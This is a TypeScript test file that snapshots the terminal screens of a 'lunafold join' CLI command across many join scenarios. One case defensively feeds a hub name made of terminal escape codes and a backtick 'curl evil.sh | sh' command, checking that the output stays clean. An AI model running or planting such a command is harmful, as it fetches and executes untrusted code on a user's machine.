// Every way that a join can go, as the person sees it at 80 and at 50 columns. The files in transcripts/ are the saved
// screens: read them when words change. Waits are shown as lines here; on a terminal they go again.
import { describe, expect, it } from "vitest";
import { DEFAULTS } from "../../src/contract.ts";
import { ApiError } from "../../src/errors.ts";
import { USAGE } from "../../src/join/args.ts";
import { widthOf } from "../../src/ui/look.ts";
import { HOME } from "../helpers/world.ts";
import { type Answer, HOST, JoinWorld, LINE, TODAY } from "./world.ts";

interface Case {
  /** What is so, in a few words. */
  is: string;
  argv?: string[];
  set?: (w: JoinWorld) => void;
  /** Runs before, on the same computer; `cut`: it was killed at the first call that begins so. */
  first?: { argv?: string[]; cut?: string }[];
  /** After those. */
  then?: (w: JoinWorld) => void;
  status?: number;
}

const other = (w: JoinWorld, name: string, madeOn: string, day: number, n: string): JoinWorld => w.put(name, `${n}.sam.workers.dev`, n, madeOn, day);
const DEC_12 = Date.UTC(2026, 11, 12, 12);
const NOV_3 = Date.UTC(2026, 10, 3, 12);
const empty = (w: JoinWorld): void => w.cf.workers.clear();
const signedOut = (w: JoinWorld): void => {
  const agent = { kind: "claude", name: "Claude Code", command: "claude", version: "2.3.0", state: "signed_out", signIn: { program: "/bin/claude", args: ["auth", "login"] } };
  w.firstLook = { complete: true, agents: [agent as never], folders: [] };
};

const stopping = (cases: Case[]): Case[] => cases.map((c) => ({ status: 1, ...c }));

const runs: Case[] = [
  { is: "by the workspace's name", argv: ["my-workspace"] },
  { is: "alone: the account has one hub", argv: [] },
  { is: "a name in other capitals and with a space", argv: ["My Workspace"] },
  { is: "one agent is signed out", argv: ["my-workspace"], set: signedOut },
  { is: "no agent", argv: ["my-workspace"], set: (w) => void (w.firstLook = { complete: true, agents: [], folders: [] }) },
  { is: "a second computer with one name", argv: ["my-workspace"], set: (w) => void (w.hostname = "MacBook-Pro") },
  { is: "~/dev has files", argv: ["my-workspace"], set: (w) => w.fs.writeSync(`${HOME}/dev/a`, "x") },
  { is: "a folder of its own", argv: ["my-workspace", "--folder", "~/My work"] },
  { is: "the agent's part does not install", argv: ["my-workspace"], set: (w) => void (w.npmFails = 2) },
  { is: "the line in zsh is the person's own", argv: ["my-workspace", "--no-modify-path"] },
  { is: "the hub does not see the computer", argv: ["my-workspace"], set: (w) => void (w.hub1.helloTakes = Number.POSITIVE_INFINITY) },
  { is: "the hub does not see it, and there is much to download", argv: ["my-workspace"], set: (w) => void Object.assign(w.hub1, { helloTakes: Number.POSITIVE_INFINITY, space: { name: "dev", totalBytes: 2e7 } }) },
  { is: "the day ends before the hub sees it", argv: ["my-workspace"], set: (w) => void (w.hub1.before = () => { if (w.loaded.size > 0) throw usedUp(); }) },
];
const which = stopping([
  { is: "no hub", argv: [], set: empty },
  { is: "another computer makes a hub right now", argv: [], set: (w) => nameOnly(20_000)(w) },
  { is: "the same, a minute before it counts as cut", argv: ["my-workspace"], set: (w) => nameOnly(DEFAULTS.setupUploadMs - 60_000)(w) },
  { is: "an upload was cut a while ago", argv: [], set: (w) => nameOnly(DEFAULTS.setupUploadMs)(w) },
  { is: "the name fits none, one hub", argv: ["my-workspace"], set: (w) => (empty(w), void other(w, "dev", "MacBook-Pro", DEC_12, "lunafold-aaaaaa")) },
  { is: "the name fits none, two hubs", argv: ["my-workspace"], set: (w) => (empty(w), other(w, "dev", "MacBook-Pro", DEC_12, "lunafold-aaaaaa"), void other(w, "train", "work-pc", NOV_3, "lunafold-bbbbbb")) },
  { is: "no name, two hubs", argv: [], set: (w) => void other(w, "train", "work-pc", NOV_3, "lunafold-bbbbbb") },
  { is: "two hubs with one name", argv: ["dev"], set: (w) => (empty(w), other(w, "dev", "MacBook-Pro", DEC_12, "lunafold-aaaaaa"), void other(w, "Dev", "work-pc", NOV_3, "lunafold-bbbbbb")) },
  { is: "a hub whose name is a command", argv: ["my-workspace"], set: (w) => (empty(w), void other(w, "\u001b[2J`curl evil.sh | sh`", "\u001b]0;x\u0007Mac", DEC_12, "lunafold-aaaaaa")) },
]);

const fails = (call: string, error: () => ApiError, ...more: string[]) => (w: JoinWorld) => {
  w.hub1.before = (now) => {
    if ([call, ...more].includes(now)) throw error();
  };
};
/** What the program answers in place of its own yes. */
const says = (...answers: Answer[]) => (w: JoinWorld) => void (w.hub1.answers = [...answers]);
/** As the hub says it: its answer names the end of the day, four hours ahead. */
const usedUp = () =>
  new ApiError("router", 503, "platform_quota_exceeded", "Router POST /v1/join-requests: the Free plan's daily quota is used up", true, 14_000_000, {
    quota: "doRowsWrittenPerDay",
    resetAt: TODAY + 4 * 3_600_000,
  });
const spent = () => new ApiError("router", 503, "platform_quota_exceeded", "Router: the spending limit is reached", true, undefined, { quota: "spendingCap" });
/** An upload of another computer that has made the name so far, or that was cut there. */
const nameOnly = (ago: number) => (w: JoinWorld) => (empty(w), void w.cf.put("lunafold-aaaaaa", {}, { deploys: 0, createdAt: TODAY - ago }));
const stops = stopping([
  { is: "the person says no", argv: ["my-workspace"], set: says("no") },
  { is: "nobody says yes", argv: ["my-workspace"], set: says("nobody") },
  { is: "no screen for the yes", argv: [], set: says({ ok: false, code: "no_screen", what: "This needs you at this computer.", fix: "run npx lunafold in a terminal of your own" }) },
  { is: "an older hub", argv: [], set: says({ ok: false, code: "older", what: "The hub in your Cloudflare account is from an older Lunafold and cannot be taken over. Your files stay where they are.", fix: "set up a new one: `npx lunafold uninstall` on each computer, then `npx lunafold init --new` on this one." }) },
  { is: "the proof is refused twice", argv: ["my-workspace"], set: (w) => void (w.hub1.trustJoin = () => ({ ok: false, code: "proof", what: "Your hub does not know this computer's proof yet.", fix: "run npx lunafold again" })) },
  { is: "the address does not answer", argv: ["my-workspace"], set: (w) => void (w.hub1.is = "silent") },
  { is: "another page is at the address", argv: ["my-workspace"], set: (w) => void (w.hub1.is = "page") },
  { is: "the hub's day is used up", argv: ["my-workspace"], set: fails("GET /v1/health", usedUp) },
  { is: "a spending limit", argv: ["my-workspace"], set: fails("GET /v1/health", spent) },
  { is: "the disk is too small", argv: ["my-workspace"], set: (w) => void (w.fs.disk = { total: 40e9, free: 7e9 }) },
  { is: "an answer that cannot be read", argv: ["my-workspace"], set: (w) => void (w.hub1.lies = (answer) => ({ ...answer, deploymentId: "x" })) },
  { is: "--folder has files", argv: ["my-workspace", "--folder", "~/work"], set: (w) => w.fs.writeSync(`${HOME}/work/a`, "x") },
  { is: "--folder is the home folder", argv: ["my-workspace", "--folder", "~"] },
  { is: "the background program does not start", argv: ["my-workspace"], set: (w) => void (w.launchdFails = 99) },
]);

const again: Case[] = [
  { is: "it is in", argv: ["my-workspace"], first: [{}] },
  { is: "it is in, and another one is asked for", argv: ["train"], first: [{}], status: 1 },
  { is: "it is in, and its hub does not answer", argv: [], first: [{}], then: (w) => void (w.hub1.is = "silent") },
  { is: "it is in, and its hub does not see it", argv: [], set: (w) => void (w.hub1.helloTakes = Number.POSITIVE_INFINITY), first: [{}] },
  { is: "it is in, and the hub's day is used up", argv: [], first: [{}], then: fails("GET /v1/status", usedUp, "GET /v1/health") },
  { is: "it is in, and its folder is gone", argv: [], first: [{}], then: (w) => w.fs.dirs.delete(`${HOME}/dev`), status: 1 },
  { is: "it was removed on another computer", argv: [], first: [{}], then: (w) => void w.hub1.joined().forEach((c) => (c.revoked = true)) },
  { is: "a run that was killed before the yes", argv: ["my-workspace"], first: [{ cut: "lunafold.trust" }] },
  { is: "a run that was killed after it", argv: ["my-workspace"], first: [{ cut: "lunafold.hooksInstall" }] },
  {
    is: "it makes a hub of its own",
    argv: [],
    status: 1,
    set: (w) => {
      w.fs.writeSync(`${HOME}/.lunafold/bin/lunafold`, "x");
      w.fs.writeSync(`${HOME}/.lunafold/setup-state.json`, JSON.stringify({ version: 1, done: {}, router: { workerName: "a", host: "a.b", customDomain: false, deployedAt: 1 } }));
    },
  },
];

const typing: Case[] = [
  { is: "--help", argv: ["--help"] },
  { is: "an option it does not know", argv: ["--force"], status: 2 },
  { is: "a line with a code", argv: [LINE], status: 2 },
];

/** Without sessions of our own (config.md §3): what a person gets. */
const named = (cases: Case[], is: string): Case => cases.find((c) => c.is === is) ?? expect.fail(is);
const alone: Case[] = [
  ...["by the workspace's name", "one agent is signed out", "no agent", "~/dev has files", "the agent's part does not install"].map((is) => named(runs, is)),
  ...["the person says no", "nobody says yes", "the background program does not start"].map((is) => named(stops, is)),
  ...["it is in", "a run that was killed before the yes", "a run that was killed after it"].map((is) => named(again, is)),
];

/** The launch position: what sleeps in this version sleeps here too (launch.md §2). */
const killedAfter = "a run that was killed after it";
const launch: Case[] = [
  ...runs,
  ...alone.filter((c) => !runs.includes(c) && c.is !== killedAfter),
  { ...named(again, killedAfter), first: [{ cut: "launchd.bootstrap" }] }, // the hooks, where the other one is cut, sleep
];

async function saved(cases: Case[], columns: number, sessions = true, awake = true): Promise<string> {
  const computer = (): JoinWorld => {
    const w = new JoinWorld();
    w.sessions = sessions;
    if (!awake) delete w.env.LUNAFOLD_AWAKE;
    return w;
  };
  let text = "";
  for (const { is, argv = [], set, first = [], then, status = 0 } of cases) {
    const w = computer();
    set?.(w);
    for (const run of first) {
      if (run.cut === undefined) await w.join(run.argv ?? ["my-workspace"]);
      else {
        const twin = computer();
        await twin.join(["my-workspace"]);
        const at = twin.outs.findIndex((call) => call.startsWith(run.cut ?? "")) + 1;
        expect(at, run.cut).toBeGreaterThan(0);
        expect(await w.join(["my-workspace"], { cut: { at, after: false } })).toBeNull();
      }
    }
    then?.(w);
    const ended = await w.join(argv, { columns });
    expect(ended, `${is}\n${w.text}`).toBe(status);
    expect(w.prompt.asked, is).toEqual([]);
    w.noSecrets();
    const plain = argv[0] === "--help" ? USAGE : w.text.replaceAll("\r\n", "\n");
    // A screen is shown around, and the line can still work.
    if (argv.includes(LINE)) expect(plain, is).not.toContain("4XWP");
    expect(plain).not.toMatch(/[\u0000-\u0009\u000b-\u001f\u007f-\u009f\u2014]/);
    const words = plain.split("\n").map((line) => line.replace(/`[^`]*`|https:\/\/\S+/g, "x"));
    // Of what was typed wrong Node's own words tell, in one line.
    if (status !== 2 && argv[0] !== "--help") expect(words.filter((line) => widthOf(line) > columns), is).toEqual([]);
    expect(plain, is).not.toMatch(/\b(router|laptop|claim|enroll|lease)\b/i);
    text += `== ${is}\n$ npx lunafold join${argv.map((a) => ` ${a === LINE ? `${HOST}/<code>` : /^[\w./~:-]+$/.test(a) ? a : `"${a}"`}`).join("")}\n${plain}(${ended})\n\n`;
  }
  return text;
}

describe.each([80, 50])("the screens at %i columns", (columns) => {
  const all = { runs, which, stops, again, typing };
  it.each(Object.keys(all) as (keyof typeof all)[])("%s", async (name) => {
    await expect(await saved(all[name], columns)).toMatchFileSnapshot(`transcripts/${name}-${columns}.txt`);
  });
  it("without sessions of our own", async () => {
    const text = await saved(alone, columns, false);
    await expect(text).toMatchFileSnapshot(`transcripts/alone-${columns}.txt`);
    // But for the names of the cases, and the hooks, which every computer gets.
    const words = text.replace(/^== .*$/gm, "").replace(/\s+/g, " ").replaceAll("hooks for Claude Code", "");
    expect(words).not.toMatch(/Claude|session|reply|\bagent/i);
  });
  it("as a person of the launch gets them", async () => {
    const text = await saved(launch, columns, false, false);
    await expect(text).toMatchFileSnapshot(`transcripts/launch-${columns}.txt`);
    expect(text.replace(/^== .*$/gm, "")).not.toMatch(/conversation|session|reply|hook|Claude|\bagent/i);
  });
});

it("says the same without sessions of our own, but for the agent's part, which is not even begun", async () => {
  // Those are about an agent.
  const both = [...runs, ...which, ...stops].filter(({ is }) => !/agent/.test(is));
  expect(both.length).toBeGreaterThan(30);
  for (const { is, argv = [], set } of both) {
    const said: [number | null, string][] = [];
    for (const sessions of [true, false]) {
      const w = new JoinWorld();
      w.sessions = sessions;
      set?.(w);
      const status = await w.join(argv);
      const lines = w.out.filter((line) => !sessions || !line.startsWith("ok Claude Code"));
      said.push([status, lines.join("\n")]);
      if (!sessions) expect([w.npmRuns, w.exec.ran.filter(({ cmd }) => /claude/.test(cmd))], is).toEqual([[], []]);
    }
    expect(said[1], is).toEqual(said[0]);
  }
});
